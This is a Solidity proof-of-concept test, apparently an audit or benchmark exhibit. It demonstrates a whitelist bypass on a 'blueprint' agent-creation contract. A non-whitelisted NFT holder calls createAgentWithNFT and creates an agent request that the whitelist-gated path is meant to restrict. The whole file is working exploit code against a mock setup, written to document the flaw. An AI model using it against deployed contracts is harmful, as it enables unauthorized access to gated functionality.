// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L02_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA11CE);
    address whitelisted = address(0xB0B);
    address worker = address(0x1234);
    bytes32 constant PROJECT1 = keccak256("project1");
    bytes32 constant PROJECT2 = keccak256("project2");
    string constant BASE64 = "base64";
    string constant SERVER = "server";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(whitelisted, 1);
        nft.mint(attacker, 2);
        blueprint.addWhitelistAddress(whitelisted);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        // Whitelisted NFT holder uses the whitelist-gated path.
        vm.prank(whitelisted);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(PROJECT1, BASE64, worker, SERVER, 1);
        assertTrue(req1 != bytes32(0), "whitelist path failed");

        // Non-whitelisted NFT holder bypasses the whitelist by calling createAgentWithNFT.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJECT2, BASE64, worker, SERVER, 2
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // The attacker is not whitelisted yet successfully created an agent request.
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        bytes32 req2 = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req2 != bytes32(0), "attacker agent not created");
    }
}
```